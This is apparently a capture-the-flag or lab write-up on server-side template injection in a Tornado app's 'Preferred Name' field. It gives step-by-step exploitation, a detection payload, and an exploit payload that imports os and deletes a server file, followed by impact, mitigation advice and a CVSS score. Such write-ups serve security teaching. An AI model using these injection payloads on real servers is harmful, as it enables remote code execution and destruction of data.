# Title: Basic Server-Side Template Injection (Code Context) via Tornado Template Injection

## Description

The application is vulnerable to **Server-Side Template Injection (SSTI)** in the **Preferred Name** field. User-supplied input is embedded directly into a Tornado template without proper validation or sanitization.

By injecting Tornado template syntax into the preferred name, an attacker can escape the intended template context and execute arbitrary Python code on the server, resulting in remote code execution.

---

## Steps to Exploit

1. Log in using the provided credentials.
2. Navigate to **My Account** and locate the **Preferred Name** field.
3. Intercept the request using Burp Suite.
4. Modify the `blog-post-author-display` parameter to include a Tornado template injection payload.
5. Forward the modified request.
6. Refresh the blog page to trigger template rendering.
7. Observe that the target file is deleted and the lab is solved.

---

## Proof of Concept

### Detection Payload

```text
user.name}}{{2*3
```

**Response:**

```text
6
```

### Exploit Payload

```text
user.name}}{%import os;os.unlink("/home/carlos/morale.txt")%}{{2*3
```

![Malicious Request](img/malicious_request.png)

Refreshing the comments page executes the injected code on the server.

![Lab Solved](img/success.png)

---

## Impact

* Arbitrary server-side code execution.
* Ability to read, modify, or delete server files.
* Exposure of sensitive application and system data.
* Potential full server compromise depending on application privileges.
* Complete loss of confidentiality, integrity, and availability.

---

## Mitigation / Remediation

1. Never render user-controlled input directly inside server-side templates.
2. Treat user input as plain data instead of executable template code.
3. Validate and sanitize all user-supplied input.
4. Use template sandboxing where supported.
5. Run the application with the principle of least privilege.
6. Keep template engines and dependencies updated.

---

## CVSS Score

**CVSS v3.1 Score:** **9.8 (Critical)**

**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

### CVSS Justification

**Attack Vector:** Network (Exploitable remotely through crafted HTTP requests)

**Attack Complexity:** Low (Requires only injection of Tornado template syntax)

**Privileges Required:** None (No elevated privileges required beyond access to the vulnerable functionality)

**User Interaction:** None (No victim interaction required)

**Scope:** Unchanged (Impact remains within the vulnerable application)

**Confidentiality Impact:** High (Allows access to sensitive server-side resources)

**Integrity Impact:** High (Enables arbitrary execution of Python code and modification of server files)

**Availability Impact:** High (Can delete files or disrupt application functionality, leading to denial of service)
